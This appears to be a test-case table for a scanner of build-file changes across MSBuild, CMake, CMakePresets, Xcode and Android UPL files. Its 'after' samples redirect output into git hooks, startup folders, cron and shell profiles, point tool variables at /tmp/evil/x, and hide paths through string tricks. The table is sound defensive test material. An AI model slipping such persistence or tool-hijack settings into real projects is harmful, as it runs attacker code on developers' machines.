    {"OutDir only a property", {{"a.csproj", "<Project><PropertyGroup><D>bin</D><OutDir>$(D)</OutDir></PropertyGroup></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><D>.git/hooks/</D><OutDir>$(D)</OutDir></PropertyGroup></Project>"}}},
    {"DownloadFile folder by property", {{"a.csproj", "<Project><PropertyGroup><D>bin</D></PropertyGroup><Target Name=\"a\"><DownloadFile SourceUrl=\"https://a.org/a\" DestinationFolder=\"$(D)\" /></Target></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><D>.git/hooks</D></PropertyGroup><Target Name=\"a\"><DownloadFile SourceUrl=\"https://a.org/a\" DestinationFolder=\"$(D)\" /></Target></Project>"}}},
    {"DownloadFile name by property becomes targets", {{"a.csproj", "<Project><PropertyGroup><D>a.txt</D></PropertyGroup><Target Name=\"a\"><DownloadFile SourceUrl=\"https://a.org/a\" DestinationFolder=\"obj\" DestinationFileName=\"$(D)\" /></Target></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><D>a.csproj.x.targets</D></PropertyGroup><Target Name=\"a\"><DownloadFile SourceUrl=\"https://a.org/a\" DestinationFolder=\"obj\" DestinationFileName=\"$(D)\" /></Target></Project>"}}},
    {"Copy to an item", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project><ItemGroup><X Include=\".git/hooks/pre-commit\" /></ItemGroup><Target Name=\"a\"><Copy SourceFiles=\"a\" DestinationFiles=\"@(X)\" /></Target></Project>"}}},
    {"Copy to a folder in metadata", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project><ItemGroup><X Include=\"a\"><To>.git/hooks</To></X></ItemGroup><Target Name=\"a\"><Copy SourceFiles=\"@(X)\" DestinationFolder=\"%(X.To)\" /></Target></Project>"}}},
    {"Csc output assembly", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Csc Sources=\"a.cs\" OutputAssembly=\"$(HOME)/bin/a.dll\" /></Target></Project>"}}},
    {"WriteCodeFragment", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project><Target Name=\"a\"><WriteCodeFragment Language=\"C#\" OutputFile=\".git/hooks/pre-commit\" AssemblyAttributes=\"@(X)\" /></Target></Project>"}}},
    {"TransformXml destination", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project><Target Name=\"a\"><TransformXml Source=\"a\" Transform=\"b\" Destination=\"b.csproj\" /></Target></Project>"}}},
    {"RegisterAssembly", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project><Target Name=\"a\"><RegisterAssembly Assemblies=\"a.dll\" /></Target></Project>"}}},
    {"CopyFileToFolders", {{"a.vcxproj", "<Project />"}}, {{"a.vcxproj", "<Project><ItemGroup><CopyFileToFolders Include=\"a.bat\"><DestinationFolders>$(APPDATA)\\Microsoft\\Windows\\Start Menu\\Programs\\Startup</DestinationFolders></CopyFileToFolders></ItemGroup></Project>"}}},
    {"CopyFileToFolders by property", {{"a.vcxproj", "<Project><PropertyGroup><D>bin</D></PropertyGroup><ItemGroup><CopyFileToFolders Include=\"a.bat\"><DestinationFolders>$(D)</DestinationFolders></CopyFileToFolders></ItemGroup></Project>"}}, {{"a.vcxproj", "<Project><PropertyGroup><D>.git/hooks</D></PropertyGroup><ItemGroup><CopyFileToFolders Include=\"a.bat\"><DestinationFolders>$(D)</DestinationFolders></CopyFileToFolders></ItemGroup></Project>"}}},
    {"ImportLibrary", {{"a.vcxproj", "<Project />"}}, {{"a.vcxproj", "<Project><ItemDefinitionGroup><Link><ImportLibrary>$(USERPROFILE)\\a.lib</ImportLibrary></Link></ItemDefinitionGroup></Project>"}}},
    {"PreprocessOutputPath", {{"a.vcxproj", "<Project />"}}, {{"a.vcxproj", "<Project><ItemDefinitionGroup><ClCompile><PreprocessToFile>true</PreprocessToFile><PreprocessOutputPath>.git\\hooks\\pre-commit</PreprocessOutputPath></ClCompile></ItemDefinitionGroup></Project>"}}},
    {"DestinationSubDirectory", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><ItemGroup><ReferenceCopyLocalPaths Include=\"a\" DestinationSubDirectory=\"../../../.git/hooks/\" /></ItemGroup></Project>"}}},
    {"PublishUrl", {}, {{"a.pubxml", "<Project><PropertyGroup><PublishUrl>$(HOME)/bin</PublishUrl></PropertyGroup></Project>"}}},
    {"IntDir", {{"a.vcxproj", "<Project />"}}, {{"a.vcxproj", "<Project><PropertyGroup><IntDir>.git\\hooks\\</IntDir></PropertyGroup></Project>"}}},
    {"CompilerGeneratedFilesOutputPath", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project><PropertyGroup><CompilerGeneratedFilesOutputPath>$(HOME)/a</CompilerGeneratedFilesOutputPath></PropertyGroup></Project>"}}},
    {"intermediate path in rsp", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project />"}, {"Directory.Build.rsp", "-p:IntermediateOutputPath=.git/hooks/"}}},
    {"startup hook in an option for the runtime", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project><ItemGroup><RuntimeHostConfigurationOption Include=\"STARTUP_HOOKS\" Value=\"$(MSBuildProjectDirectory)/a.dll\" /></ItemGroup></Project>"}}},
    {"command in a list of items", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Exec Command=\"@(X)\" /></Target><ItemGroup><X Include=\"touch a\" /></ItemGroup></Project>"}}},
    {"Exec metadata changed", {{"a.csproj", "<Project><ItemGroup><X Include=\"a\"><Run>true</Run></X></ItemGroup><Target Name=\"a\"><Exec Command=\"%(X.Run)\" /></Target></Project>"}}, {{"a.csproj", "<Project><ItemGroup><X Include=\"a\"><Run>evil</Run></X></ItemGroup><Target Name=\"a\"><Exec Command=\"%(X.Run)\" /></Target></Project>"}}},
    {"Exec item changed", {{"a.csproj", "<Project><ItemGroup><X Include=\"true\" /></ItemGroup><Target Name=\"a\"><Exec Command=\"%(X.Identity)\" /></Target></Project>"}}, {{"a.csproj", "<Project><ItemGroup><X Include=\"evil\" /></ItemGroup><Target Name=\"a\"><Exec Command=\"%(X.Identity)\" /></Target></Project>"}}},
    {"PreBuildEvent in ItemDefinitionGroup metadata by property", {{"a.vcxproj", "<Project><PropertyGroup><C>true</C></PropertyGroup><ItemDefinitionGroup><PreBuildEvent><Command>$(C)</Command></PreBuildEvent></ItemDefinitionGroup></Project>"}}, {{"a.vcxproj", "<Project><PropertyGroup><C>evil</C></PropertyGroup><ItemDefinitionGroup><PreBuildEvent><Command>$(C)</Command></PreBuildEvent></ItemDefinitionGroup></Project>"}}},
    {"CppLinker", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><CppLinker>x</CppLinker><CppCompilerAndLinker>x</CppCompilerAndLinker></PropertyGroup></Project>"}}},
    {"ILLinkTasksAssembly", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><ILLinkTasksAssembly>x</ILLinkTasksAssembly></PropertyGroup></Project>"}}},
    {"TrimmerCustomSteps", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><ItemGroup><_TrimmerCustomSteps Include=\"x.dll\" Type=\"A\" /></ItemGroup><PropertyGroup><_TrimmerCustomSteps>x.dll</_TrimmerCustomSteps></PropertyGroup></Project>"}}},
    {"TrimmerExtraArgs", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><_ExtraTrimmerArgs>--custom-step A,x.dll</_ExtraTrimmerArgs></PropertyGroup></Project>"}}},
    {"LinkerArg in native aot", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><ItemGroup><LinkerArg Include=\"-fuse-ld=/x\" /></ItemGroup></Project>"}}},
    {"IlcArg", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><ItemGroup><IlcArg Include=\"--jitpath:x.so\" /></ItemGroup></Project>"}}},
    {"Crossgen2ExtraCommandLineArgs", {{"a.csproj", "<Project />"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><PublishReadyToRunCrossgen2ExtraArgs>--jitpath:x.so</PublishReadyToRunCrossgen2ExtraArgs></PropertyGroup></Project>"}}},
    {"setting CMAKE_CUDA_HOST_LINK_LAUNCHER", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_CUDA_HOST_LINK_LAUNCHER /tmp/evil/x)"}}},
    {"setting CMAKE_GET_OS_RELEASE_FALLBACK_SCRIPTS", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_GET_OS_RELEASE_FALLBACK_SCRIPTS /tmp/evil/x)"}}},
    {"setting CMAKE_CXX_COMPILER_PREDEFINES_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_CXX_COMPILER_PREDEFINES_COMMAND /tmp/evil/x)"}}},
    {"setting CMAKE_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_COMMAND /tmp/evil/x)"}}},
    {"setting CPACK_APK_SDK_ROOT", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_SDK_ROOT /tmp/evil)"}}},
    {"setting CPACK_APK_NDK_ROOT", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_NDK_ROOT /tmp/evil)"}}},
    {"setting CPACK_APK_BUILD_TOOLS_DIRECTORY", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_BUILD_TOOLS_DIRECTORY /tmp/evil)"}}},
    {"setting CPACK_APK_AAPT", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_AAPT /tmp/evil/x)"}}},
    {"setting CPACK_APK_JAVA_HOME", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_JAVA_HOME /tmp/evil)"}}},
    {"setting CPACK_APK_MAVEN_REPOSITORIES", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_MAVEN_REPOSITORIES /tmp/evil/x)"}}},
    {"setting CPACK_APK_MAVEN_DEPENDENCIES", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_APK_MAVEN_DEPENDENCIES /tmp/evil/x)"}}},
    {"setting CPACK_INNOSETUP_EXECUTABLE_ARGUMENTS", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_INNOSETUP_EXECUTABLE_ARGUMENTS /tmp/evil/x)"}}},
    {"setting CPACK_IFW_ROOT", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_IFW_ROOT /tmp/evil)"}}},
    {"setting CPACK_IFW_BINARYCREATOR_EXECUTABLE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_IFW_BINARYCREATOR_EXECUTABLE /tmp/evil/x)"}}},
    {"setting CPACK_IFW_REPOGEN_EXECUTABLE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CPACK_IFW_REPOGEN_EXECUTABLE /tmp/evil/x)"}}},
    {"setting CMAKE_C_CREATE_ASSEMBLY_SOURCE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_C_CREATE_ASSEMBLY_SOURCE /tmp/evil/x)"}}},
    {"setting CMAKE_C_ARCHIVE_CREATE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_C_ARCHIVE_CREATE /tmp/evil/x)"}}},
    {"setting CMAKE_C_INCLUDE_WHAT_YOU_USE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_C_INCLUDE_WHAT_YOU_USE /tmp/evil/x)"}}},
    {"setting CTEST_CVS_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CTEST_CVS_COMMAND /tmp/evil/x)"}}},
    {"setting CTEST_SVN_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CTEST_SVN_COMMAND /tmp/evil/x)"}}},
    {"setting CTEST_GIT_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CTEST_GIT_COMMAND /tmp/evil/x)"}}},
    {"setting CTEST_HG_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CTEST_HG_COMMAND /tmp/evil/x)"}}},
    {"setting CTEST_P4_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CTEST_P4_COMMAND /tmp/evil/x)"}}},
    {"setting CTEST_BZR_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CTEST_BZR_COMMAND /tmp/evil/x)"}}},
    {"setting CMAKE_CROSSCOMPILING_EMULATOR", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CMAKE_CROSSCOMPILING_EMULATOR /tmp/evil/x)"}}},
    {"setting VCPKG_INSTALLED_DIR", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(VCPKG_INSTALLED_DIR /tmp/evil)"}}},
    {"setting CONAN_COMMAND", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(CONAN_COMMAND /tmp/evil/x)"}}},
    {"setting DOXYGEN_MSCGEN_TOOL", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(DOXYGEN_MSCGEN_TOOL /tmp/evil/x)"}}},
    {"setting DOXYGEN_MSCGEN_PATH", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(DOXYGEN_MSCGEN_PATH /tmp/evil)"}}},
    {"setting QT_QMAKE_EXECUTABLE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(QT_QMAKE_EXECUTABLE /tmp/evil/x)"}}},
    {"call in capital letters", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "CMAKE_LANGUAGE(CALL Execute_Process COMMAND x)"}}},
    {"rename install by genex", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "install(FILES hook DESTINATION $<1:$ENV{HOME}/bin>)"}}},
    {"env var in a second file", {{"CMakeLists.txt", "include(a.cmake)\nfile(COPY a DESTINATION $ENV{D})"}, {"a.cmake", "set(ENV{D} ${CMAKE_BINARY_DIR})"}}, {{"CMakeLists.txt", "include(a.cmake)\nfile(COPY a DESTINATION $ENV{D})"}, {"a.cmake", "set(ENV{D} ${CMAKE_SOURCE_DIR}/.git/hooks)"}}},
    {"replaced in two steps", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(REPLACE \"@@\" \"hooks\" D \".git/@@\")\nstring(REPLACE \"a\" \"b\" E \"${D}\")\nfile(COPY a DESTINATION ${CMAKE_SOURCE_DIR}/${E})"}}},
    {"concat of parts", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(CONCAT D \".g\" \"it/ho\" \"oks\")\nfile(COPY a DESTINATION ${CMAKE_SOURCE_DIR}/${D})"}}},
    {"join of parts", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(L .git hooks)\nstring(JOIN \"/\" D ${L})\nfile(COPY a DESTINATION ${CMAKE_SOURCE_DIR}/${D})"}}},
    {"list join of parts", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set(L .git hooks)\nlist(JOIN L \"/\" D)\nfile(COPY a DESTINATION ${CMAKE_SOURCE_DIR}/${D})"}}},
    {"cmake_path append", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "cmake_path(SET D ${CMAKE_SOURCE_DIR})\ncmake_path(APPEND D .git hooks)\nfile(COPY a DESTINATION ${D})"}}},
    {"string TOLOWER", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(TOLOWER \".GIT/HOOKS\" D)\nfile(COPY a DESTINATION ${CMAKE_SOURCE_DIR}/${D})"}}},
    {"ascii", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "string(ASCII 46 103 105 116 D)\nfile(COPY hooks DESTINATION ${CMAKE_SOURCE_DIR}/${D})"}}},
    {"function parameter as folder", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put d)\n  file(COPY a DESTINATION ${d})\nendfunction()\nput(${CMAKE_SOURCE_DIR}/.git/hooks)"}}},
    {"function parameter as folder of git", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "function(put d)\n  file(COPY hooks DESTINATION ${d})\nendfunction()\nput(${CMAKE_SOURCE_DIR}/.git)"}}},
    {"function parameter by variable", {{"CMakeLists.txt", "function(put d)\n  file(COPY a DESTINATION ${d})\nendfunction()\nset(X ${CMAKE_BINARY_DIR})\nput(${X})"}}, {{"CMakeLists.txt", "function(put d)\n  file(COPY a DESTINATION ${d})\nendfunction()\nset(X ${CMAKE_SOURCE_DIR}/.git/hooks)\nput(${X})"}}},
    {"foreach over folders", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "foreach(d IN ITEMS ${CMAKE_BINARY_DIR} ${CMAKE_SOURCE_DIR}/.git/hooks)\n  file(COPY a DESTINATION ${d})\nendforeach()"}}},
    {"custom command redirect 2>", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E cat a 2>.git/hooks/pre-commit)"}}},
    {"custom command redirect >> joined", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E echo \"all: x\" >>GNUmakefile)"}}},
    {"custom command redirect by variable", {{"CMakeLists.txt", "set(F a.txt)\nadd_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E echo \"x\" > ${F})"}}, {{"CMakeLists.txt", "set(F .git/hooks/pre-commit)\nadd_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E echo \"x\" > ${F})"}}},
    {"archive unpacked in the home folder", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E tar xf a.tar WORKING_DIRECTORY $ENV{HOME})"}}},
    {"tar -C", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "add_custom_target(a ALL COMMAND ${CMAKE_COMMAND} -E tar xf a.tar -C $ENV{HOME})"}}},
    {"property GLOBAL RULE_LAUNCH_CUSTOM", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "set_property(GLOBAL PROPERTY RULE_LAUNCH_CUSTOM x)"}}},
    {"block scope PROPAGATE", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "block(PROPAGATE CMAKE_C_COMPILER_LAUNCHER)\n  set(CMAKE_C_COMPILER_LAUNCHER x)\nendblock()"}}},
    {"command for a variable that is watched", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "variable_watch(CMAKE_CURRENT_LIST_DIR execute_thing)"}}},
    {"file GENERATE with TARGET property", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(GENERATE OUTPUT $<TARGET_PROPERTY:a,X>/pre-commit INPUT a)\nset_target_properties(a PROPERTIES X ${CMAKE_SOURCE_DIR}/.git/hooks)"}}},
    {"query for the instrumentation of CMake", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", "file(WRITE ${CMAKE_BINARY_DIR}/.cmake/instrumentation/v1/query/a.json \"{\\\"callbacks\\\":[\\\"x\\\"]}\")"}}},
    {"preset vendor / include from env", {}, {{"CMakePresets.json", "{\"version\": 7, \"include\": [\"$penv{HOME}/a.json\"]}"}}},
    {"preset installDir hooks", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"installDir\": \"${sourceDir}/.git/hooks\"}]}"}}},
    {"preset binaryDir in .git", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"binaryDir\": \"${sourceDir}/.git/hooks\"}]}"}}},
    {"preset output runtime dir", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_RUNTIME_OUTPUT_DIRECTORY\": \"${sourceDir}/.git/hooks\"}}]}"}}},
    {"preset own cmake command", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"cmakeExecutable\": \"x\"}]}"}}},
    {"preset predefines command", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_CXX_COMPILER_PREDEFINES_COMMAND\": \"x\"}}]}"}}},
    {"preset fallback script", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_GET_OS_RELEASE_FALLBACK_SCRIPTS\": \"x\"}}]}"}}},
    {"package preset", {}, {{"CMakePresets.json", "{\"version\": 6, \"packagePresets\": [{\"name\": \"a\", \"configFile\": \"/tmp/x.cmake\", \"variables\": {\"CPACK_RPM_CHANGELOG_FILE\": \"a.txt\"}}]}"}}},
    {"package preset projects", {}, {{"CMakePresets.json", "{\"version\": 6, \"packagePresets\": [{\"name\": \"a\", \"variables\": {\"CPACK_INSTALL_CMAKE_PROJECTS\": \"/tmp/x;a;ALL;/\"}}]}"}}},
    {"package preset directory", {}, {{"CMakePresets.json", "{\"version\": 6, \"packagePresets\": [{\"name\": \"a\", \"packageDirectory\": \"$env{HOME}/bin\"}]}"}}},
    {"build preset with another makefile", {}, {{"CMakePresets.json", "{\"version\": 6, \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"-f\", \"x\"]}]}"}}},
    {"preset that draws its graph into a git hook", {}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"graphviz\": \"${sourceDir}/.git/hooks/pre-commit\"}]}"}}},
    {"preset that writes its trace into a git hook", {}, {{"CMakePresets.json", "{\"version\": 7, \"configurePresets\": [{\"name\": \"a\", \"trace\": {\"mode\": \"on\", \"redirect\": \"${sourceDir}/.git/hooks/pre-commit\"}}]}"}}},
    {"preset cache list", {}, {{"CMakePresets.json", "{\"version\": 3, \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_INSTALL_BINDIR\": {\"type\": \"PATH\", \"value\": \"$env{HOME}/bin\"}}}]}"}}},
    {"Xcode: resources folder", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a; UNLOCALIZED_RESOURCES_FOLDER_PATH = \"../../../.git/hooks\";}; name = Debug; };\n}; }"}}},
    {"Xcode: contents folder by setting", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {W = a; CONTENTS_FOLDER_PATH = \"$(W)\";}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {W = \"../../.git/hooks\"; CONTENTS_FOLDER_PATH = \"$(W)\";}; name = Debug; };\n}; }"}}},
    {"Xcode: executable suffix", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {EXECUTABLE_SUFFIX = \"/../../../.git/hooks/pre-commit\";}; name = Debug; };\n}; }"}}},
    {"Xcode: wrapper extension", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {WRAPPER_EXTENSION = \"x/../../../Library/LaunchAgents/a\";}; name = Debug; };\n}; }"}}},
    {"Xcode: executable path", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {EXECUTABLE_PATH = \"../../.git/hooks/pre-commit\";}; name = Debug; };\n}; }"}}},
    {"Xcode: into .git", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {CONFIGURATION_BUILD_DIR = \"$(SRCROOT)/.git\";}; name = Debug; };\n}; }"}}},
    {"Xcode: into .husky", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {CONFIGURATION_BUILD_DIR = \"$(SRCROOT)/.husky\";}; name = Debug; };\n}; }"}}},
    {"Xcode: into etc cron", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {SYMROOT = \"/etc/cron.d\";}; name = Debug; };\n}; }"}}},
    {"Xcode: derived", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {DERIVED_FILE_DIR = \"$(HOME)/bin\"; DERIVED_FILES_DIR = \"$(HOME)/bin\";}; name = Debug; };\n}; }"}}},
    {"Xcode: objroot", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {OBJROOT = \"$(HOME)/bin\";}; name = Debug; };\n}; }"}}},
    {"Xcode: generated header", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {SWIFT_OBJC_INTERFACE_HEADER_NAME = \"../../../.git/hooks/pre-commit\";}; name = Debug; };\n}; }"}}},
    {"Xcode: linkmap", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {LD_GENERATE_MAP_FILE = YES; LD_MAP_FILE_PATH = \"$(HOME)/.zshrc\";}; name = Debug; };\n}; }"}}},
    {"Xcode: strip tool", {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {A = a;}; name = Debug; };\n}; }"}}, {{"a.xcodeproj/project.pbxproj", "// !$*UTF8*$!\n{ objects = {\nD = {isa = XCBuildConfiguration; buildSettings = {STRIP = x; DSYMUTIL = x; CODESIGN = x; LIPO = x;}; name = Debug; };\n}; }"}}},
    {"Android: gradle.properties", {{"a_UPL.xml", "<root><init/></root>"}}, {{"a_UPL.xml", "<root><prebuildCopies><copyFile src=\"$S(PluginDir)/a.txt\" dst=\"$S(BuildDir)/gradle/gradle.properties\"/></prebuildCopies></root>"}}},
    {"Android: buildSrc", {{"a_UPL.xml", "<root><init/></root>"}}, {{"a_UPL.xml", "<root><prebuildCopies><copyDir src=\"$S(PluginDir)/a\" dst=\"$S(BuildDir)/gradle/buildSrc\"/></prebuildCopies></root>"}}},
    {"Android: hooks", {{"a_UPL.xml", "<root><init/></root>"}}, {{"a_UPL.xml", "<root><resourceCopies><copyFile src=\"$S(PluginDir)/a\" dst=\"$S(BuildDir)/../../.git/hooks/pre-commit\"/></resourceCopies></root>"}}},
    {"Android: parameters for Gradle", {{"a_UPL.xml", "<root><init/></root>"}}, {{"a_UPL.xml", "<root><gradleParameters><insert>x</insert></gradleParameters></root>"}}},
    {"MSBuild: ObjCopyName by property", {{"a.csproj", "<Project><PropertyGroup><T>objcopy</T><ObjCopyName>$(T)</ObjCopyName></PropertyGroup></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><T>./x</T><ObjCopyName>$(T)</ObjCopyName></PropertyGroup></Project>"}}},
